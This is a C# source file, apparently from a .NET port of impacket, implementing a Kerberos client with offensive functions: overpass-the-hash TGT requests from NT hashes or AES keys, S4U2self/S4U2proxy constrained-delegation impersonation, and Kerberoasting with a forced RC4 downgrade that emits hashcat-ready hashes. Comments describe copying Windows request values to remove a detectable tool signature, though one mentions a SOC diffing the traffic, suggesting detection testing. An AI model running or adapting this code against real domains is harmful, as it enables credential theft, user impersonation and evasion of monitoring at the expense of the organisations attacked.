using System.Security.Cryptography;

namespace DotNetPacket.Protocols.Krb5;

/// <summary>A Ticket-Granting Ticket obtained from the AS exchange: the ticket itself plus the session key.</summary>
public sealed record Tgt(
    byte[] Ticket,
    int SessionKeyEtype,
    byte[] SessionKey,
    DateTimeOffset? EndTime,
    string Realm,
    string User,
    string ServiceName,
    byte[]? TicketFlags = null,
    DateTimeOffset? AuthTime = null,
    DateTimeOffset? StartTime = null,
    DateTimeOffset? RenewTill = null);

/// <summary>A service ticket and its session key, ready to build an AP-REQ against the service.</summary>
public sealed record ServiceTicket(
    byte[] Ticket,
    int SessionKeyEtype,
    byte[] SessionKey,
    string Realm,
    string User,
    string? ServerName = null,
    DateTimeOffset? EndTime = null,
    DateTimeOffset? AuthTime = null,
    DateTimeOffset? StartTime = null,
    DateTimeOffset? RenewTill = null,
    byte[]? Flags = null);

/// <summary>
/// High-level Kerberos client orchestration. <see cref="GetTgt"/> performs the full pre-auth AS
/// exchange over RC4-HMAC — the getTGT.py path — proving the client key and returning a usable TGT
/// (ticket + session key). This is the foundation the TGS examples (GetUserSPNs, getST) build on.
/// </summary>
public static class KerberosClient
{
    /// <summary>
    /// The requested ticket end-time / renew-till a real Windows client puts in the AS-REQ and
    /// TGS-REQ req-body: the fixed far-future sentinel <c>20370913024805Z</c> (2037-09-13 02:48:05
    /// UTC), the long-standing Windows "KerbLifetime forever" marker. impacket instead sends
    /// <c>now + 1 day</c>, and so did we — a clean tool tell, since a Windows logon never requests a
    /// one-day lifetime. The KDC clamps the *actual* ticket lifetime to policy regardless (RFC 4120
    /// §5.4.1: <c>till</c>/<c>rtime</c> are only *requested* times), so the far-future request is
    /// accepted, not honoured verbatim — a pure wire divergence. See docs/WIRE_DIFF.md (2026-12-18).
    /// </summary>
    public static readonly DateTimeOffset WindowsForeverTill =
        new DateTimeOffset(2037, 9, 13, 2, 48, 5, TimeSpan.Zero);

    /// <summary>
    /// Requests a TGT for <paramref name="user"/>@<paramref name="realm"/> from the KDC at
    /// <paramref name="kdcHost"/> with a password. First probes the KDC for its supported etypes and
    /// salt (PA-ETYPE-INFO2), picks the strongest profile it offers — AES-256, then AES-128, then RC4,
    /// matching impacket's default — derives the client key and sends a PA-ENC-TIMESTAMP pre-auth.
    /// Throws with the KDC error on failure (e.g. wrong password -> KDC_ERR_PREAUTH_FAILED).
    /// </summary>
    public static Tgt GetTgt(string kdcHost, string realm, string user, string password, int port = 88)
    {
        realm = realm.ToUpperInvariant();
        (int etype, byte[] salt, int iterations) = ProbeEtypeInfo(kdcHost, realm, user, port);
        byte[] clientKey = Krb5Cipher.StringToKey(etype, password, salt, iterations);
        // Password path: advertise the full Windows etype list. We hold the password, so we could derive
        // a key for any of them, but we pre-auth with (and the KDC replies in) the single strongest etype
        // the account has — the one ProbeEtypeInfo chose — so the reply stays decryptable with clientKey.
        return GetTgtWithKeyEtype(kdcHost, realm, user, clientKey, etype, port, Krb5Constants.WindowsPreauthEtypes);
    }

    /// <summary>
    /// Overpass-the-hash: request a TGT with the RC4 client key (the NT hash) supplied directly — the
    /// <c>-k -hashes</c> path, no password needed.
    /// </summary>
    public static Tgt GetTgtWithKey(string kdcHost, string realm, string user, byte[] clientKey, int port = 88)
        => GetTgtWithKeyEtype(kdcHost, realm, user, clientKey, Krb5Constants.Rc4Hmac, port);

    /// <summary>
    /// The shared pre-auth AS exchange: builds a PA-ENC-TIMESTAMP AS-REQ encrypted with
    /// <paramref name="clientKey"/> under <paramref name="etype"/>, and decrypts the AS-REP enc-part
    /// (key usage 3) to recover the TGT session key.
    /// </summary>
    /// <param name="advertisedEtypes">
    /// Optional etype list for the AS-REQ req-body. Null (overpass-the-hash) advertises only
    /// <paramref name="etype"/>, the one etype the caller holds a key for. The password path passes
    /// <see cref="Krb5Constants.WindowsPreauthEtypes"/> so the request looks like a real Windows logon.
    /// </param>
    public static Tgt GetTgtWithKeyEtype(string kdcHost, string realm, string user, byte[] clientKey, int etype, int port = 88, int[]? advertisedEtypes = null)
    {
        realm = realm.ToUpperInvariant();

        DateTimeOffset now = DateTimeOffset.UtcNow;
        DateTimeOffset till = WindowsForeverTill;
        uint nonce = (uint)RandomNumberGenerator.GetInt32(int.MaxValue);
        byte[] confounder = Krb5Cipher.NewConfounder(etype);

        byte[] req = AsReq.BuildPreauth(realm, user, clientKey, nonce, till, now, now.Microsecond, confounder, etype, advertisedEtypes: advertisedEtypes);
        KerberosResponse resp = KerberosResponse.Parse(KerberosTcpClient.SendReceive(kdcHost, req, port));
        if (!resp.IsAsRep)
        {
            throw new InvalidOperationException($"AS exchange failed: {Krb5Constants.DescribeError(resp.ErrorCode)}");
        }

        // AS-REP enc-part is encrypted with the client key, key usage 3.
        byte[] plaintext = Krb5Cipher.Decrypt(etype, clientKey, 3, resp.EncPartCipher);
        EncKdcRepPart part = EncKdcRepPart.Parse(plaintext);

        return new Tgt(resp.Ticket, part.SessionKeyEtype, part.SessionKey, part.EndTime, realm, user, $"krbtgt/{realm}",
            part.Flags, part.AuthTime, part.StartTime, part.RenewTill);
    }

    /// <summary>
    /// Sends a no-pre-auth AS-REQ to learn the KDC's supported etypes + salt from the
    /// KDC_ERR_PREAUTH_REQUIRED error's PA-ETYPE-INFO2, and returns the strongest supported
    /// (etype, salt, PBKDF2 iterations). Falls back to AES-256 with the AD default salt
    /// (<c>REALM + user</c>) if the KDC returns no usable ETYPE-INFO2.
    /// </summary>
    private static (int Etype, byte[] Salt, int Iterations) ProbeEtypeInfo(string kdcHost, string realm, string user, int port)
    {
        byte[] defaultSalt = System.Text.Encoding.UTF8.GetBytes(realm + user);

        uint nonce = (uint)RandomNumberGenerator.GetInt32(int.MaxValue);
        byte[] probe = AsReq.Build(realm, user, nonce, WindowsForeverTill, Krb5Constants.DefaultEtypes);
        KerberosResponse resp = KerberosResponse.Parse(KerberosTcpClient.SendReceive(kdcHost, probe, port));

        // A non-preauth account answered straight away: no ETYPE-INFO2, so use its enc-part etype.
        if (resp.IsAsRep)
        {
            return (resp.EncPartEtype, defaultSalt, AesCtsCrypto.DefaultIterations);
        }

        if (resp.ErrorCode != Krb5Constants.KdcErrPreauthRequired)
        {
            throw new InvalidOperationException($"AS probe failed: {Krb5Constants.DescribeError(resp.ErrorCode)}");
        }

        EtypeInfo2Entry? best = EtypeInfo2.Parse(resp.EData)
            .Where(e => Krb5Cipher.IsSupported(e.Etype))
            .OrderByDescending(e => Krb5Cipher.Preference(e.Etype))
            .FirstOrDefault();

        if (best is null)
        {
            return (Krb5Constants.Aes256CtsHmacSha1, defaultSalt, AesCtsCrypto.DefaultIterations);
        }

        return (best.Etype, best.Salt ?? defaultSalt, best.Iterations);
    }

    /// <summary>
    /// The credential-to-service-ticket path shared by every Kerberos (<c>-k</c>) client (SMB, LDAP):
    /// obtain a TGT by the configured method — AES key (<c>-aesKey</c>), NT hash (<c>-hashes</c>, RC4
    /// overpass-the-hash), or a password (probes the KDC and prefers AES-256) — then request a service
    /// ticket for <paramref name="spn"/>. Exactly one of <paramref name="aesKey"/>/<paramref name="ntHash"/>
    /// should be set for overpass-the-hash; otherwise the password is used.
    /// </summary>
    /// <summary>
    /// A TGT loaded from a ccache (<c>KRB5CCNAME</c> / <c>-ccache</c>). When set, the <c>-k</c> paths use
    /// it instead of requesting a fresh TGT — matching how impacket's <c>-k</c> is driven by a ccache.
    /// </summary>
    public static Tgt? LoadedTgt { get; set; }

    public static ServiceTicket GetServiceTicketForSpn(
        string kdcHost, string realm, string user, string password, byte[]? ntHash, byte[]? aesKey, string spn, int port = 88)
    {
        if (LoadedTgt is { } cached)
        {
            return GetServiceTicket(kdcHost, cached, spn, port);
        }

        Tgt tgt;
        if (aesKey is { } ak)
        {
            int etype = ak.Length == 32 ? Krb5Constants.Aes256CtsHmacSha1 : Krb5Constants.Aes128CtsHmacSha1;
            tgt = GetTgtWithKeyEtype(kdcHost, realm, user, ak, etype, port);
        }
        else if (ntHash is { } nh)
        {
            tgt = GetTgtWithKey(kdcHost, realm, user, nh, port);
        }
        else
        {
            tgt = GetTgt(kdcHost, realm, user, password, port);
        }

        return GetServiceTicket(kdcHost, tgt, spn, port);
    }

    /// <summary>
    /// Requests a service ticket for <paramref name="spn"/> (e.g. <c>cifs/host.realm</c>) using the
    /// TGT, decrypts the TGS-REP enc-part with the TGT session key (key usage 8) to recover the
    /// service session key, and returns the full ticket + that key — the material an AP-REQ needs to
    /// authenticate to the service. This is the getST path behind Kerberos (-k) SMB/LDAP login.
    /// </summary>
    public static ServiceTicket GetServiceTicket(string kdcHost, Tgt tgt, string spn, int port = 88)
    {
        DateTimeOffset now = DateTimeOffset.UtcNow;
        DateTimeOffset till = WindowsForeverTill;
        uint nonce = (uint)RandomNumberGenerator.GetInt32(int.MaxValue);
        byte[] confounder = Krb5Cipher.NewConfounder(tgt.SessionKeyEtype); // sized to the TGT etype (RC4 8, AES 16)

        byte[] req = TgsReq.Build(tgt, spn, nonce, till, now, now.Microsecond, confounder);
        TgsRep rep = TgsRep.Parse(KerberosTcpClient.SendReceive(kdcHost, req, port));
        if (!rep.IsTgsRep)
        {
            throw new InvalidOperationException($"TGS exchange failed for {spn}: {Krb5Constants.DescribeError(rep.ErrorCode)}");
        }

        // TGS-REP enc-part is encrypted with the TGT session key (its etype), key usage 8.
        byte[] plaintext = Krb5Cipher.Decrypt(tgt.SessionKeyEtype, tgt.SessionKey, 8, rep.EncPartCipher);
        EncKdcRepPart part = EncKdcRepPart.Parse(plaintext);
        return new ServiceTicket(rep.Ticket, part.SessionKeyEtype, part.SessionKey, tgt.Realm, tgt.User,
            spn, part.EndTime, part.AuthTime, part.StartTime, part.RenewTill, part.Flags);
    }

    /// <summary>
    /// S4U2self: using the service's own <paramref name="tgt"/>, request a service ticket to itself on
    /// behalf of <paramref name="impersonate"/> and return the raw ticket (the additional-ticket for
    /// the S4U2proxy step). This is the first half of constrained-delegation abuse (getST.py).
    /// </summary>
    public static byte[] GetS4u2SelfTicket(string kdcHost, Tgt tgt, string impersonate, int port = 88)
    {
        DateTimeOffset now = DateTimeOffset.UtcNow;
        DateTimeOffset till = WindowsForeverTill;
        uint nonce = (uint)RandomNumberGenerator.GetInt32(int.MaxValue);
        byte[] confounder = Krb5Cipher.NewConfounder(tgt.SessionKeyEtype);

        byte[] req = S4uReq.BuildS4u2Self(tgt, impersonate, tgt.Realm, tgt.User, nonce, till, now, now.Microsecond, confounder);
        TgsRep rep = TgsRep.Parse(KerberosTcpClient.SendReceive(kdcHost, req, port));
        if (!rep.IsTgsRep)
        {
            throw new InvalidOperationException($"S4U2self failed for {impersonate}: {Krb5Constants.DescribeError(rep.ErrorCode)}");
        }

        return rep.Ticket;
    }

    /// <summary>
    /// S4U2proxy: using <paramref name="s4u2SelfTicket"/> as an additional-ticket, request a ticket to
    /// <paramref name="targetSpn"/> on behalf of the impersonated user, and return it — the usable
    /// delegation ticket. The TGS-REP enc-part is decrypted with the TGT session key (usage 8).
    /// </summary>
    public static ServiceTicket GetS4u2ProxyTicket(string kdcHost, Tgt tgt, byte[] s4u2SelfTicket, string targetSpn, string impersonate, int port = 88)
    {
        DateTimeOffset now = DateTimeOffset.UtcNow;
        DateTimeOffset till = WindowsForeverTill;
        uint nonce = (uint)RandomNumberGenerator.GetInt32(int.MaxValue);
        byte[] confounder = Krb5Cipher.NewConfounder(tgt.SessionKeyEtype);

        byte[] req = S4uReq.BuildS4u2Proxy(tgt, s4u2SelfTicket, targetSpn, nonce, till, now, now.Microsecond, confounder);
        TgsRep rep = TgsRep.Parse(KerberosTcpClient.SendReceive(kdcHost, req, port));
        if (!rep.IsTgsRep)
        {
            throw new InvalidOperationException($"S4U2proxy failed for {targetSpn}: {Krb5Constants.DescribeError(rep.ErrorCode)}");
        }

        byte[] plaintext = Krb5Cipher.Decrypt(tgt.SessionKeyEtype, tgt.SessionKey, 8, rep.EncPartCipher);
        EncKdcRepPart part = EncKdcRepPart.Parse(plaintext);
        return new ServiceTicket(rep.Ticket, part.SessionKeyEtype, part.SessionKey, tgt.Realm, impersonate,
            targetSpn, part.EndTime, part.AuthTime, part.StartTime, part.RenewTill, part.Flags);
    }

    /// <summary>
    /// The full constrained-delegation flow (getST.py <c>-impersonate</c>): S4U2self then S4U2proxy,
    /// yielding a service ticket to <paramref name="targetSpn"/> as <paramref name="impersonate"/>.
    /// </summary>
    public static ServiceTicket GetConstrainedDelegationTicket(string kdcHost, Tgt tgt, string impersonate, string targetSpn, int port = 88)
    {
        byte[] selfTicket = GetS4u2SelfTicket(kdcHost, tgt, impersonate, port);
        return GetS4u2ProxyTicket(kdcHost, tgt, selfTicket, targetSpn, impersonate, port);
    }

    /// <summary>
    /// Requests a service ticket for <paramref name="spn"/> using <paramref name="tgt"/> and returns
    /// the Kerberoast hash string (<paramref name="account"/> is the owning account's name, used only
    /// to label the hash). Throws with the KDC error on failure.
    /// </summary>
    public static string Kerberoast(string kdcHost, Tgt tgt, string spn, string account,
        int serviceEtype = Krb5Constants.Rc4Hmac, int port = 88)
    {
        DateTimeOffset now = DateTimeOffset.UtcNow;
        DateTimeOffset till = WindowsForeverTill;
        uint nonce = (uint)RandomNumberGenerator.GetInt32(int.MaxValue);
        byte[] confounder = Krb5Cipher.NewConfounder(tgt.SessionKeyEtype); // sized to the TGT etype (RC4 8, AES 16)

        // The service ticket's enc-part etype is forced to serviceEtype: RC4 (23) is the classic
        // crackability downgrade; AES-256 (18) / AES-128 (17) exercise the modern roast path and
        // produce $krb5tgs$18/17 material — both profiles the SOC wants to capture and diff.
        byte[] req = TgsReq.Build(tgt, spn, nonce, till, now, now.Microsecond, confounder, serviceEtype: serviceEtype);
        TgsRep rep = TgsRep.Parse(KerberosTcpClient.SendReceive(kdcHost, req, port));
        if (!rep.IsTgsRep)
        {
            throw new InvalidOperationException($"TGS exchange failed for {spn}: {Krb5Constants.DescribeError(rep.ErrorCode)}");
        }

        return KerbTgsRoast.Hashcat(rep.TicketEtype, account, tgt.Realm, spn, rep.TicketCipher);
    }
}
